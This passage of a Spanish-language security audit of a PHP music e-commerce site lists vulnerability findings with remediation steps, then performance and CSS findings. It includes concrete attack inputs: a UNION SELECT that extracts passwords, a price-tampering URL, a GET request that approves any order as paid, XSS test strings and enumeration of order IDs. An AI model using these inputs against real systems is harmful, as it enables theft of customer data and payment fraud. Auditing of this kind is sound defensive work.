- **Análisis:** el control de acceso se aplicó a la vista y se omitió en el controlador. La protección es aparente: el formulario del modal hace `POST` al propio endpoint, que no valida nada.
- **Impacto:** cualquier visitante anónimo puede despublicar productos, borrar direcciones, cambiar precios, renombrar categorías y géneros, y alterar tarifas de envío. Impacto comercial directo y desfiguración del catálogo.
- **Recomendación:** incluir una guarda común al inicio de **todos** los endpoints, con `session_start()`, verificación de `MM_Username_Panel`, comprobación de método (`POST`) y token CSRF; devolver `401/403` en JSON. Mientras se implementa, denegar el acceso a `ajax_contenido_*.php` por `.htaccess` no es viable (los usan las páginas), por lo que la corrección debe ser de código y **urgente**.
- **Verificación:** petición anónima a cada endpoint (GET y POST) debe devolver 401/403 sin efectos en la base; prueba automatizada que recorra los 12 archivos.

#### SEC-010 — Aprobación de pedidos sin autenticación
- **Categoría:** Seguridad · **Estado:** Confirmado · **Severidad:** Crítica · **Prioridad:** P0
- **Ubicación:** `ajax_contenido_ticket.php:149-172`; enlace generado en `:323`.
- **Evidencia:** `if(isset($_GET['pagado']) and ($_GET['pagado']==1)) { UPDATE pedido SET estatus=3, descripcion_estatus='PAGADO' …; $correo_comprador=$_GET['email']; include_once("mail_confirmacion_pago.php"); }`. Sin sesión, sin CSRF, sin comprobación de propiedad y con el destinatario del correo controlado por el parámetro `email`.
- **Análisis:** una sola petición GET anónima marca cualquier pedido como pagado y envía un correo de confirmación a la dirección elegida. Además, permite usar la infraestructura de correo del sitio para enviar mensajes a terceros (abuso de relé).
- **Impacto:** falsificación de registros financieros (pedidos pagados sin pago), envío de correo no solicitado desde el dominio, pérdida de trazabilidad contable.
- **Recomendación:** convertir en `POST` autenticado con CSRF y verificación de rol; derivar el correo del destinatario de la base (`usuarios_ecommerce.email`), nunca de la URL; registrar quién cambió el estado y cuándo (auditoría).
- **Verificación:** `GET` anónimo con `pagado=1` debe devolver 403 y no modificar el pedido; el correo debe ir siempre al titular del pedido.

#### SEC-011 — Acceso a pedidos ajenos (IDOR)
- **Categoría:** Seguridad · **Estado:** Confirmado · **Severidad:** Alta · **Prioridad:** P0
- **Ubicación:** `ajax_contenido_ticket.php:67`, `:100`, `:112`, `:119`; `estampa.php:54`, `:129`.
- **Evidencia:** todas las consultas filtran solo por `pedido.id = $_GET['id_pedido']`; en ningún punto se compara `pedido.id_usuario` con `$_SESSION['USUARIO_ECOMMERCE']['id']`. El endpoint no exige sesión.
- **Análisis:** el identificador del pedido es un entero secuencial. Enumerando `id_pedido=1..N` se obtiene, para cada pedido, nombre, correo, teléfono, dirección completa, productos y total. `js/ticket_handler.js` incluso dispone de caché por identificador, lo que facilita el recorrido.
- **Impacto:** exfiltración masiva de datos personales de clientes sin autenticación.
- **Recomendación:** exigir sesión y comprobar la propiedad (`WHERE id=? AND id_usuario=?`) o rol administrativo; usar identificadores no secuenciales (UUID) para enlaces compartibles; registrar accesos anómalos.
- **Verificación:** un cliente autenticado no debe poder leer el pedido de otro; prueba automatizada con dos sesiones.

#### SEC-012 — Inyección SQL por concatenación en la capa pública
- **Categoría:** Seguridad · **Estado:** Confirmado · **Severidad:** Crítica · **Prioridad:** P0
- **Ubicación:** ~45 sitios; tabla completa en §11.2. Representativos: `catalogo.php:46,88,103,145,212`; `generos.php:38,47`; `firelink.php:46,74,83,97,124`; `js_despliega_art.php:88,126,147,166,187,219`; `ajax_contenido_borra_prod.php:94`; `ajax_contenido_ticket.php:67,100`; `reporte_excel.php:53,60,67`; `pago.php:115,128,213`; `js_estados.php:35`; `form_nueva_direccion.php:43,50`.
- **Evidencia:** concatenación directa de `$_GET`/`$_POST` en cadenas SQL, sin entrecomillado ni conversión. Ejemplo: `$query_ProductosPagination = "SELECT * FROM productos where categoria=".$_GET['categoria']." and prendido=1";` (`catalogo.php:103`).
- **Análisis:** la mayoría de los puntos son **públicos y sin autenticación**, lo que convierte la inyección en una técnica de extracción directa: `catalogo.php?categoria=0 UNION SELECT usr,psw,…` devuelve columnas de `usuarios` en el propio HTML. La inyección ciega no es necesaria: los errores del motor se muestran (SEC-024).
- **Impacto:** lectura y modificación de toda la base de datos; extracción de contraseñas en claro (SEC-008); escalada a control administrativo.
- **Recomendación:** sentencias preparadas en el 100 % de las consultas; eliminar la concatenación; validar tipos (`filter_input` con `FILTER_VALIDATE_INT`); desactivar la visualización de errores en producción.
- **Verificación:** batería de pruebas con comillas, `UNION`, `AND 1=1`, comentarios SQL y comodines en cada parámetro documentado en §11.2, ejecutada contra *staging*; todas deben devolver resultados vacíos o error controlado.

#### SEC-013 — Exportación completa de pedidos sin autenticación
- **Categoría:** Seguridad · **Estado:** Confirmado · **Severidad:** Alta · **Prioridad:** P0
- **Ubicación:** `reporte_excel.php:1-3` (cabeceras), `:53`, `:60`, `:67` (consultas), sin `session_start` ni comprobación.
- **Evidencia:** el archivo emite `Content-Type: application/vnd.ms-excel` y `content-disposition: attachment;filename=Reporte_Fonarte.xls`, con `SELECT * FROM pedido` en un rango de fechas aportado por `$_POST`, sin ninguna guarda de sesión.
- **Análisis:** combina dos defectos: ausencia de autorización y ausencia de validación de entrada. Un `POST` anónimo con `tipo=1&fecha_inicio=2000-01-01&fecha_final=2030-01-01` devuelve todos los pedidos; una comilla en `fecha_inicio` permite inyectar.
- **Impacto:** descarga completa del histórico de pedidos (importes, usuarios, cupones) sin autenticación.
- **Recomendación:** mover a una sección autenticada, validar fechas con `DateTime`, aplicar `LIMIT` y registro de auditoría de exportaciones.
- **Verificación:** `POST` anónimo devuelve 401/403; el archivo se audita en un registro de exportaciones.

#### SEC-014 — XSS reflejado
- **Categoría:** Seguridad · **Estado:** Confirmado · **Severidad:** Alta · **Prioridad:** P1
- **Ubicación:** `ajax_contenido_borra_prod.php:109` (`<h4>…<?php echo $_GET['id_producto']; ?>`) y `:135` (`value="<?php echo $_GET['id_producto']; ?>"`); `busqueda.php:126` (`<title><?php echo $_GET['artista']; ?></title>`); `ajax_contenido_borra_dir.php:93`; `ajax_contenido_borra_prod_otro.php:114`; `ajax_contenido_selecciona_dir.php:311`; `ajax_contenido_ticket.php:181,311,323`.
- **Evidencia:** parámetros de URL impresos sin `htmlspecialchars`, en algunos casos dentro de atributos (`value`, `action`, `href`), lo que permite salir del atributo y cerrar la etiqueta.
- **Análisis:** el XSS reflejado en un endpoint **sin autenticación** permite construir un enlace que ejecuta script en el origen del sitio. El caso de `<title>` permite cerrar la etiqueta (`</title><script>…`) y ejecutar.
- **Impacto:** robo de cookies de sesión (agravado por SEC-021), redirección a sitios de *phishing*, acciones en nombre del usuario.
- **Recomendación:** escapar siempre en la emisión con `htmlspecialchars($v, ENT_QUOTES|ENT_SUBSTITUTE, 'UTF-8')`; convertir los identificadores a entero antes de imprimirlos; añadir CSP.
- **Verificación:** `?id_producto="><script>alert(1)</script>` debe renderizarse como texto; escaneo automatizado sin hallazgos en esos parámetros.

#### SEC-015 — XSS almacenado de cliente hacia administrador
- **Categoría:** Seguridad · **Estado:** Confirmado · **Severidad:** Alta · **Prioridad:** P1
- **Ubicación:** entrada: `registrate_procesa.php:65-68` (nombre, apellidos, email sin sanear); salida: `ajax_contenido_ticket.php:270` (`$row_Usuario['nombre'|'apepat'|'apemat']`), `:271` (`email`), `:279-285` (`nombre_recibe`, `tel_recibe`, `calle`, `colonia`, `muni_dele`, `cp`, `entre_calle_1/2`); render en cliente: `js/ticket_handler.js:74`.
- **Evidencia:** los valores se insertan en la base tal cual y se imprimen sin escapar; el administrador los visualiza al abrir el ticket desde `bienvenida.php:234`, donde el HTML se inyecta con `innerHTML`.
- **Análisis:** el atacante controla la entrada por un formulario **público** y la salida se ejecuta en el navegador del **administrador**. No requiere ninguna credencial. Cadena completa descrita en §11.3.
- **Impacto:** secuestro de la sesión administrativa, ejecución de acciones privilegiadas en nombre del administrador, persistencia (el dato queda almacenado).
- **Recomendación:** escapar en `ajax_contenido_ticket.php`; sustituir `innerHTML` por construcción de DOM con `textContent`; añadir `HttpOnly` a la cookie de sesión; validar el formato del nombre en el alta.
- **Verificación:** registrar un usuario con `<img src=x onerror=alert(1)>` en el nombre y abrir su ticket: debe mostrarse el texto literal.

#### SEC-016 — XSS almacenado en fichas y listados públicos
- **Categoría:** Seguridad · **Estado:** Confirmado · **Severidad:** Media · **Prioridad:** P1
- **Ubicación:** 204 puntos; ejemplos `producto_detalle.php:247` (`<title>`), `index.php:347,397,451,500` (`artista`, `album`), `index.php:465`, `admin_ver_producto.php` (30 puntos), `admin_cupon.php` (6), `pedido_resto_mundo.php` (10), `mi_perfil.php:152`.
- **Evidencia:** `echo $row_*[...]` sin escapar en todo el sistema; 24 usos de `htmlspecialchars` frente a 204 emisiones.
- **Análisis:** la entrada la controla el administrador, por lo que el vector real requiere acceso al panel (que hoy es alcanzable por SEC-006). No obstante, el mismo defecto permite que cualquier XSS reflejado o de cliente se convierta en persistente, y los campos `promo`/`descripcion` admiten HTML por diseño.
- **Impacto:** persistencia de código en páginas públicas; desfiguración; redirección de visitantes.
- **Recomendación:** escapar en la emisión de forma sistemática; si se necesita HTML enriquecido en `descripcion`, sanearlo con una lista blanca (`HTML Purifier`) al guardar.
- **Verificación:** guardar un producto con `"><script>` en `artista` y comprobar que se muestra como texto.

#### SEC-017 — Manipulación del precio del carrito
- **Categoría:** Seguridad (lógica de negocio) · **Estado:** Confirmado · **Severidad:** Crítica · **Prioridad:** P0
- **Ubicación:** `producto_detalle.php:194-222` (alta en carrito), `:212` (`GetSQLValueString($_GET['precio'], "int")`); propagación en `ajax_contenido_selecciona_dir.php:248-297` (`:265-266` precio, `:273` subtotal, `:285` total, `:288-294` `UPDATE pedido`); variante en `producto_detalle_otro.php:172-178`.
- **Evidencia:** el precio se toma de la URL, no de la tabla `precios`. La cadena completa de la traza está en §9.6. `id_producto_fonarte`, `artista` y `album` también proceden de `$_GET`.
- **Análisis:** el cliente controla el importe unitario de lo que compra. No hay ninguna verificación posterior contra `productos.clave_precio` → `precios.precio`. Tampoco se valida `cantidad` (admite 0 y valores negativos en `carrito.php:57`), lo que permitiría reducir el total por otra vía.
- **Impacto:** fraude económico directo: compra de cualquier disco a un peso (o a un importe negativo), con pedido válido y correo de confirmación real.
- **Recomendación:** eliminar `precio`, `artista`, `album` e `id_producto_fonarte` de la URL; leerlos en el servidor a partir de `id_producto` (`SELECT … FROM productos JOIN precios …`); validar `cantidad` en rango 1..N; recalcular el total **siempre** en el servidor antes de crear el pedido; registrar el precio unitario aplicado para auditoría.
- **Verificación:** `?add_carrito=1&id_producto=5&precio=1` debe agregar el producto a su precio real; prueba de importe negativo debe ser rechazada; el total del pedido debe coincidir con la suma de precios de catálogo.

#### SEC-018 — Ausencia de CSRF y operaciones de estado por GET
- **Categoría:** Seguridad · **Estado:** Confirmado · **Severidad:** Alta · **Prioridad:** P1
- **Ubicación:** todos los formularios y enlaces de acción; ver tabla en §11.4. Destacan `d_semana.php:60-70`, `lanzamientos.php:70-80`, `novedades.php:63-72`, `en_detalle.php:62-71` (borrado por GET), `ajax_contenido_ticket.php:149` (aprobación por GET) y `producto_detalle.php:194` (alta de carrito por GET).
- **Evidencia:** 0 tokens CSRF en el árbol; se buscó `csrf`, `token`, `nonce`, `hash_equals` sin resultados. Los formularios solo envían un campo `MM_update`/`MM_insert`/`inserta` con valor fijo.
- **Análisis:** los campos `MM_*` son constantes conocidas: no verifican intención ni origen. Cualquier página externa puede disparar las acciones con un `<img src>` (GET) o un formulario autoenviado (POST).
- **Impacto:** un administrador que visite una página maliciosa puede borrar secciones del catálogo o aprobar pedidos sin saberlo; un cliente puede recibir productos no solicitados en el carrito.
- **Recomendación:** token por sesión (`random_bytes`), validado con `hash_equals`; operaciones de estado solo por `POST`; `SameSite=Lax` en la cookie de sesión; comprobar `Origin`/`Referer`.
- **Verificación:** un `POST` sin token debe rechazarse con 403; un `GET` a una acción de escritura debe devolver 405.

#### SEC-019 — Función de escapado neutralizada (causa raíz)
- **Categoría:** Seguridad · **Estado:** Confirmado · **Severidad:** Alta · **Prioridad:** P0
- **Ubicación:** 60 archivos; ejemplo canónico `index.php:3-32`, con `:10` comentada. En `login.php:15`, `catalogo.php:15`, `pago.php:24`, `footer` de casi toda la base.
- **Evidencia:** la línea `#$theValue = function_exists("mysql_real_escape_string") ? …` está comentada con `#`; el caso `"text"` se limita a `"'" . $theValue . "'"`.
- **Análisis:** alguien desactivó el escapado (probablemente por un fallo de codificación) y el sistema siguió "funcionando", lo que consolidó el defecto. La función se percibe como saneadora y no lo es, de modo que cada nuevo desarrollo la reutiliza confiadamente.
- **Impacto:** es la causa raíz de SEC-006, SEC-007 y SEC-012; cualquier parche que no la elimine deja el sistema inyectable.
- **Recomendación:** eliminar la función y toda dependencia de ella; prohibir su reaparición mediante revisión de código; documentar la regla en el README real.
- **Verificación:** la función no existe en el árbol; todas las consultas usan `bind_param`.

#### SEC-020 — Carga de archivos sin autenticación ni validación de contenido
- **Categoría:** Seguridad · **Estado:** Confirmado · **Severidad:** Alta · **Prioridad:** P1
- **Ubicación:** `sube_foto_portada.php:1-48`, `sube_foto_secundaria.php`, `sube_foto_portada_play.php`, `sube_foto_secundaria_play.php`.
- **Evidencia:** no hay `session_start()` ni comprobación de sesión; la validación se limita a la extensión (`:10-13`); el nombre original se usa en la ruta (`:24`, `:37`): `"img/caratulas/" . date('Y_m_d_H_i_s') . "__" . $nombre1`; no se comprueba el tipo MIME real, ni las dimensiones, ni el tamaño.
- **Análisis:** la lista blanca de extensiones **impide** guardar un `.php`, lo que descarta la ejecución remota directa y debe reconocerse como una mitigación existente. Sin embargo: (a) cualquier anónimo puede escribir archivos en el *webroot* (desfiguración, agotamiento de disco); (b) el nombre concatenado permite *path traversal* con `../` si el cliente envía un nombre manipulado; (c) una imagen válida con contenido PHP embebido se sirve como imagen (no ejecuta) salvo mala configuración del servidor.
- **Impacto:** escritura arbitraria de archivos, agotamiento del espacio en disco (663 MB ya usados), posible sobrescritura en directorios superiores.
- **Recomendación:** exigir sesión administrativa y CSRF; renombrar en el servidor (hash + extensión derivada del MIME verificado con `finfo`); validar dimensiones y tamaño; re-codificar con GD/Imagick (elimina contenido embebido); almacenar fuera del *webroot* o con permisos de solo lectura y `Content-Type` forzado por el servidor.
- **Verificación:** `POST` anónimo debe devolver 401; un archivo con doble extensión o nombre con `../` debe rechazarse; el archivo guardado debe tener nombre generado por el servidor.

#### SEC-021 — Sesiones sin endurecer
- **Categoría:** Seguridad · **Estado:** **Probable** (depende de `php.ini`) · **Severidad:** Media · **Prioridad:** P2
- **Ubicación:** `login.php:2-4`, `:67` (comentado); `cuenta.php:3`, `:84`; `salir.php:10-14`; 43 archivos con `session_start()`.
- **Evidencia:** 0 usos de `session_set_cookie_params`, `ini_set('session.cookie_httponly')`, `SameSite`; la llamada `session_regenerate_id(true)` está comentada; el cierre de sesión solo hace `unset`; la contraseña se guarda en la sesión.
- **Análisis:** si el `php.ini` de producción no activa `session.cookie_httponly` ni `session.use_strict_mode`, la cookie es accesible desde JavaScript (lo que convierte cualquier XSS en robo de sesión) y susceptible de fijación. No puede confirmarse sin ver el servidor, de ahí la clasificación.
- **Impacto:** secuestro de sesión administrativa o de cliente; persistencia del acceso tras el cierre de sesión del lado del servidor.
- **Recomendación:** `session_set_cookie_params(['httponly'=>true,'secure'=>true,'samesite'=>'Lax'])` antes de `session_start()`; `session_regenerate_id(true)` al autenticar; `session_destroy()` al salir; `session.use_strict_mode=1`.
- **Verificación:** `php -i | Select-String session.cookie` en el servidor; inspección de la cookie en el navegador (debe mostrar `HttpOnly`, `Secure`, `SameSite`).

#### SEC-022 — Directorio `.git` dentro del *webroot*
- **Categoría:** Seguridad · **Estado:** **Probable** · **Severidad:** Alta · **Prioridad:** P1
- **Ubicación:** `C:\xampp\htdocs\www.fonartelatino.com\.git` (~1 115 MB), en la raíz servida por Apache.
- **Evidencia:** el directorio existe en el *document root*; el `.htaccess` no contiene ninguna regla que lo bloquee (no hay `<DirectoryMatch>`, `RedirectMatch` ni `RewriteRule` para `.git`).
- **Análisis:** si la configuración de Apache permite el acceso a archivos que empiezan por punto (valor por omisión en muchas instalaciones), `/.git/config` revela el remoto y `/.git/logs/HEAD` el historial; con herramientas públicas pueden reconstruirse los objetos y obtener **todo el código y los secretos históricos**, incluso después de purgar el historial del remoto. No se pudo probar por HTTP porque el servidor local está detenido.
- **Impacto:** exposición total del código fuente y de las credenciales históricas.
- **Recomendación:** sacar el repositorio del *webroot* (desplegar solo el contenido) y añadir denegación explícita:
  `RedirectMatch 404 /\.git` y `RewriteRule (^|/)\.(git|svn|env) - [F,L]`.
- **Verificación:** `curl https://<sitio>/.git/config` debe devolver 404/403.

#### SEC-023 — Documentación interna y datos comerciales públicos
- **Categoría:** Seguridad · **Estado:** Confirmado · **Severidad:** Media · **Prioridad:** P1
- **Ubicación:** `implementation_plan.md`, `implementation_plan_fase1.md`, `implementation_plan_v2.md`, `README.md`, `CHANGELOG.md`, `pasos.txt`, `Documento_Ejecutivo_Modernizacion_Fonarte_Latino.docx`, `Analisis Belive.xlsx`, `Analisis Orchard.xlsx`, `Comparativa Belive VS Orchard.xlsx`, `Actividades Allan.xlsx`, `Tablas Youtube.xlsx`, `Videos (1).xlsx`, `Copia de Videos (1).xlsx`, `etiquetas videos Orchard`.
- **Evidencia:** todos están en la raíz servida; el `.htaccess` no bloquea `.md`, `.txt`, `.xlsx` ni `.docx`. Varios están rastreados por Git (T6).
- **Análisis:** `CHANGELOG.md` y `implementation_plan.md` **enumeran las vulnerabilidades del sitio** y describen su arquitectura interna; los `.xlsx` contienen análisis comerciales y de catálogo. Es un mapa del ataque servido públicamente.
- **Impacto:** reducción del esfuerzo de reconocimiento para un atacante; exposición de información comercial y de terceros (Belive, Orchard).
- **Recomendación:** retirar del *webroot*; mantenerlos en un repositorio privado o en un directorio no servido; bloquear por extensión en `.htaccess`.
- **Verificación:** `curl` a cada ruta devuelve 403/404.

#### SEC-024 — Mensajes de error de base de datos expuestos
- **Categoría:** Seguridad · **Estado:** Confirmado · **Severidad:** Media · **Prioridad:** P1
- **Ubicación:** 267 ocurrencias de `or die(mysqli_error($conexion))`; ejemplos `catalogo.php:47`, `ajax_contenido_borra_prod.php:95`, `pago.php:115`.
- **Evidencia:** el mensaje del motor se imprime en la respuesta HTTP; 0 usos de `error_log`.
- **Análisis:** los errores revelan nombres de tabla y columna y el fragmento de consulta, lo que permite construir inyecciones precisas (SEC-012). La ausencia de registro implica que el equipo no ve esos errores.
- **Impacto:** facilitación del ataque y pérdida de información operativa.
- **Recomendación:** `display_errors=Off` en producción, `log_errors=On` fuera del *webroot*; sustituir los `die()` por una función que registre y devuelva una página de error genérica.
- **Verificación:** provocar un error controlado y comprobar que el usuario ve un mensaje genérico y que el detalle aparece en el registro.

#### SEC-025 — Dependencias front-end obsoletas
- **Categoría:** Seguridad · **Estado:** Confirmado · **Severidad:** Media · **Prioridad:** P2
- **Ubicación:** `js/jquery.js` (1.11.1), `jquery.js` raíz (1.6.4), `login.php:139` (1.12.0), `css/bootstrap.min.css` (3.3.6), `font-awesome/` (4.x), `js/jqBootstrapValidation.js`, `tablas_dinamicas/jquery.min.js` (2.1.3).
- **Evidencia:** firmas de versión en cabecera (T10). Sin `composer.json`/`package.json` en la aplicación, no hay gestor que las actualice.
- **Análisis:** las tres versiones de jQuery anteriores a 3.5.0 son vulnerables a XSS en `.html()`, `$.ajax` y `parseHTML`; las anteriores a 3.4.0, a *prototype pollution* en `$.extend`. Bootstrap 3 no recibe parches.
- **Impacto:** explotación desde el cliente, agravada por la ausencia de CSP.
- **Recomendación:** unificar en jQuery 3.7.x, planificar Bootstrap 5, fijar versiones, añadir verificación de integridad (SRI) cuando se use CDN, y usar `composer`/`npm` para poder auditar.
- **Verificación:** `composer audit` / `npm audit` sin vulnerabilidades altas; una sola versión por biblioteca.

#### SEC-026 — Formularios de contacto con `mail()` y cabeceras derivadas de entrada
- **Categoría:** Seguridad · **Estado:** Confirmado · **Severidad:** Baja · **Prioridad:** P3
- **Ubicación:** `mail/contact.php:19`; `bin/contact_me.php:18-23`; `js/contact_me.js`.
- **Evidencia:** `$headers .= "Reply-To: $email_address"` con `$email_address` proveniente de `$_POST`; el destinatario es fijo (`your-email@your-domain.com` en `bin/contact_me.php`, valor de plantilla nunca sustituido).
- **Análisis:** el destinatario fijo limita el abuso a un relé; el riesgo real es la inyección de cabeceras por saltos de línea en `Reply-To` (mitigado parcialmente por `FILTER_VALIDATE_EMAIL`) y la existencia de un script de plantilla sin función aparente en el sitio.
- **Impacto:** bajo; correo malformado y código de plantilla sin mantenimiento.
- **Recomendación:** eliminar `bin/contact_me.php` y `mail/contact.php` si no se usan (no se encontró ningún formulario que los invoque); si se usan, migrar a PHPMailer con validación.
- **Verificación:** búsqueda de referencias desde el HTML público; prueba de envío con `Reply-To` manipulado.

#### SEC-027 — Contraseña almacenada en la sesión del cliente
- **Categoría:** Seguridad · **Estado:** Confirmado · **Severidad:** Baja · **Prioridad:** P3
- **Ubicación:** `cuenta.php:84` (`$_SESSION['USUARIO_ECOMMERCE'] = $row_LoginRS;` — la fila completa incluye `psw`); `login.php:72` (`$_SESSION['USUARIO']`).
- **Evidencia:** la fila se asigna íntegra; el resto del código usa `['id']`, `['nombre']`, `['email']`, pero la contraseña permanece en el almacén de sesión (servidor y, según la configuración, serialización en disco).
- **Análisis:** amplía innecesariamente la superficie: cualquier volcado del directorio de sesiones, un `var_dump` accidental o un `print_r` (ya presente en `mi_perfil.php:152`) puede exponer la contraseña en claro.
- **Impacto:** bajo pero evitable; agravado por SEC-008.
- **Recomendación:** seleccionar solo las columnas necesarias (`id`, `nombre`, `email`) y nunca la contraseña; eliminar `print_r` de la vista.
- **Verificación:** `var_dump($_SESSION)` no debe contener la clave `psw`.

### 18.7 Registro detallado — Rendimiento

#### PERF-001 — Imágenes sin optimizar servidas a tamaño completo
- **Categoría:** Rendimiento · **Estado:** Confirmado · **Severidad:** Alta · **Prioridad:** P2
- **Ubicación:** `img/caratulas/` (1 517 archivos); emisión en `index.php:340,390,444,493`; `catalogo.php` (grid); `producto_detalle.php`.
- **Evidencia:** medidas de §12.1: 1 665 imágenes, 663.2 MB, media 408 KB, máxima 5.9 MB; 1 163 carátulas > 200 KB y 538 > 500 KB. En la emisión se fija `width:165px !important; height:165px !important` sobre el archivo original.
- **Análisis:** el navegador descarga el original completo para pintar una miniatura; el coste es proporcional al tamaño del archivo, no al espacio en pantalla. No hay variantes generadas.
- **Impacto:** el activo más pesado del sitio y el principal candidato a degradar la experiencia móvil. **La mejora porcentual no se afirma: no se midió.**
- **Recomendación:** generar variantes (p. ej. 165, 330 y 800 px) en WebP con `gd`/`imagick` en la subida; servir con `srcset`/`sizes`; conservar el original solo para la ficha.
- **Verificación:** medir el peso transferido de `/` y `/catalogo` antes y después con las herramientas de red del navegador, sobre *staging*.

#### PERF-002 — Sin carga diferida, sin `srcset` y sin WebP
- **Categoría:** Rendimiento · **Estado:** Confirmado · **Severidad:** Media · **Prioridad:** P2
- **Ubicación:** todo el HTML generado.
- **Evidencia:** 0 coincidencias de `loading="lazy"`, `srcset` y `.webp` en los archivos PHP.
- **Análisis:** todas las imágenes de una página se solicitan al cargar, incluidas las que están fuera de pantalla (el catálogo muestra 30 por página).
- **Impacto:** peticiones y bytes innecesarios en la carga inicial.
- **Recomendación:** `loading="lazy"` en las imágenes bajo el pliegue, `fetchpriority="high"` en la primera; formatos modernos con alternativa.
- **Verificación:** el número de peticiones iniciales debe reducirse y las imágenes diferidas deben cargarse al hacer *scroll*.

#### PERF-003 — `ORDER BY RAND()` en el inicio
- **Categoría:** Rendimiento · **Estado:** Confirmado · **Severidad:** Media · **Prioridad:** P2
- **Ubicación:** `index.php:65`, `:103`, `:140`, `:177`; `producto_detalle.php:153`, `:184`; `producto_detalle_otro.php:111`.
- **Evidencia:** cuatro consultas del inicio terminan en `ORDER BY RAND()` **sin `LIMIT`**.
- **Análisis:** MySQL debe generar un valor aleatorio por fila y ordenar el conjunto completo, cuatro veces por visita. El coste crece con el catálogo.
- **Impacto:** trabajo de CPU y de ordenación proporcional al total de productos en cada carga del inicio.
- **Recomendación:** seleccionar por `id` aleatorio con subconsulta sobre `MAX(id)`, o mantener una tabla de destacados actualizada por proceso programado, o cachear el bloque generado.
- **Verificación:** `EXPLAIN` sin `Using temporary; Using filesort` y comparación de filas examinadas.

#### PERF-004 — Consultas del inicio sin `LIMIT`
- **Categoría:** Rendimiento · **Estado:** Confirmado · **Severidad:** Media · **Prioridad:** P2
- **Ubicación:** `index.php:36-65`, `:74-103`, `:111-140`, `:148-177`.
- **Evidencia:** las cuatro consultas devuelven todas las filas de `productos` unidas a la tabla de selección correspondiente; los bucles `do/while` (`:312`, `:364`, `:419`, `:467`) emiten todas.
- **Análisis:** el contenido del inicio depende de cuántos discos el administrador haya marcado; no hay tope técnico. Un uso intensivo del panel puede volver el inicio inmanejable sin que nadie lo note.
- **Impacto:** el rendimiento del inicio queda bajo control del operador de contenido.
- **Recomendación:** `LIMIT` explícito por sección (p. ej. 12-20) y control de la cantidad desde el panel.
- **Verificación:** marcar 100 lanzamientos y comprobar que el inicio sigue mostrando un máximo fijo.

#### PERF-005 — Conteo de paginación con `SELECT *`
- **Categoría:** Rendimiento · **Estado:** Confirmado · **Severidad:** Media · **Prioridad:** P2
- **Ubicación:** `catalogo.php:46-49` y `:103-106`; `firelink.php:46-50` y `:97`; `otros.php`.
- **Evidencia:** se ejecuta `SELECT * FROM productos WHERE …` y se usa `mysqli_num_rows()` como total de registros; después se repite la consulta con `LIMIT`.
- **Análisis:** para paginar se materializa dos veces el conjunto completo (una sin límite). Con `SELECT COUNT(*)` el motor resolvería el conteo sin transferir filas.
- **Impacto:** doble trabajo por cada página de catálogo.
- **Recomendación:** `SELECT COUNT(*)` para el total y una consulta con `LIMIT` para la página.
- **Verificación:** `EXPLAIN` de la consulta de conteo debe mostrar `Using index` y no transferir filas al cliente.

#### PERF-006 — CSS crítico generado en línea
- **Categoría:** Rendimiento · **Estado:** Confirmado · **Severidad:** Baja · **Prioridad:** P3
- **Ubicación:** `menu.php:87` → `estilos.php` (6 133 B de `<style>`), incluido por todas las páginas públicas y administrativas.
- **Evidencia:** el bloque `<style>` se emite dentro del `<head>` en cada petición.
- **Análisis:** el CSS no se cachea, no se minifica, no se comparte entre navegaciones y bloquea el renderizado. Su contenido es estático (no depende de datos).
- **Impacto:** bytes repetidos en cada visita y peor caché.
- **Recomendación:** extraer a `css/site.css`, versionar y cachear; dejar en línea solo lo estrictamente crítico.
- **Verificación:** el `<head>` no contiene `<style>` de más de 1 KB; `Cache-Control` presente en la hoja.

#### PERF-007 — Sin compresión ni caché HTTP
- **Categoría:** Rendimiento · **Estado:** **Probable** · **Severidad:** Media · **Prioridad:** P2
- **Ubicación:** `.htaccess` (42 líneas, sin `mod_deflate`/`mod_expires`/`Cache-Control`).
- **Evidencia:** no hay directivas de compresión ni de expiración en el `.htaccess`; podrían existir en la configuración global del hosting, no visible.
- **Análisis:** HTML, CSS y JS se sirven sin comprimir y sin instrucciones de caché, lo que obliga a revalidar en cada visita. La confirmación requiere inspeccionar los encabezados de respuesta.
- **Impacto:** bytes y peticiones evitables en cada navegación.
- **Recomendación:** añadir `mod_deflate` para texto, `Cache-Control: public, max-age=…` para activos versionados y `no-cache` para HTML; verificar con `curl -I`.
- **Verificación:** `Accept-Encoding: gzip` devuelve `Content-Encoding: gzip`; los activos devuelven `Cache-Control`.

#### PERF-008 — Recursos duplicados y dependencias externas
- **Categoría:** Rendimiento · **Estado:** Confirmado · **Severidad:** Baja · **Prioridad:** P3
- **Ubicación:** `firelinkPlantilla.php:263-266` (misma hoja dos veces), `login.php:139,233` (dos jQuery), `index.php:521-555` (SDK de Facebook y *widget* de Twitter), `Google Fonts` en >30 archivos.
- **Evidencia:** §12.3. `index.php:543` contiene además una etiqueta `</style>` de cierre sin apertura.
- **Análisis:** peticiones y bytes duplicados; los *widgets* sociales añaden scripts de terceros bloqueantes y de tamaño considerable en la página principal.
- **Impacto:** carga inicial más lenta y dependencia de terceros para el *render*.
- **Recomendación:** eliminar duplicados, sustituir *widgets* sociales por enlaces estáticos, alojar las fuentes localmente o usar `font-display: swap`.
- **Verificación:** conteo de peticiones por página y ausencia de duplicados en la pestaña de red.

### 18.8 Registro detallado — CSS

#### CSS-001 — Hojas de estilo sin uso
- **Categoría:** CSS · **Estado:** Confirmado · **Severidad:** Baja · **Prioridad:** P3
- **Ubicación:** `css/style.css` (41 KB, solo referenciada por `digitales.php:24`), `css/tarjeta.css` (5.5 KB, sin referencias), `css/estilo.css` (746 B, solo en `firelinkPlantillav1.php:270`).
- **Evidencia:** búsqueda de referencias en los 119 archivos PHP: §13.1.
- **Análisis:** se mantienen y se despliegan hojas de plantillas abandonadas, lo que confunde sobre cuál es el tema vigente (el tema real está en `estilos.php`).
- **Impacto:** confusión en el mantenimiento; riesgo de que un cambio se aplique en el archivo equivocado.
- **Recomendación:** eliminar o mover a una carpeta `legacy/` no servida.
- **Verificación:** ninguna hoja del árbol carece de referencias.

#### CSS-002 — Estilos en línea masivos
- **Categoría:** CSS · **Estado:** Confirmado · **Severidad:** Media · **Prioridad:** P3
- **Ubicación:** 546 atributos `style="…"`; ejemplos `index.php:317,340,444,493`, `admin_*.php` (formularios completos con `style`).
- **Evidencia:** conteo por patrón sobre los archivos PHP.
- **Análisis:** los estilos en línea tienen máxima prioridad y anulan la hoja de estilos; impiden tematizar el sitio, invalidan `!important` de clase y aumentan el peso del HTML.
- **Impacto:** cualquier rediseño exige editar el HTML generado por PHP en decenas de archivos.
- **Recomendación:** extraer a clases en una hoja propia, empezando por los patrones repetidos (`width:165px`, `background-color:#244e58`).
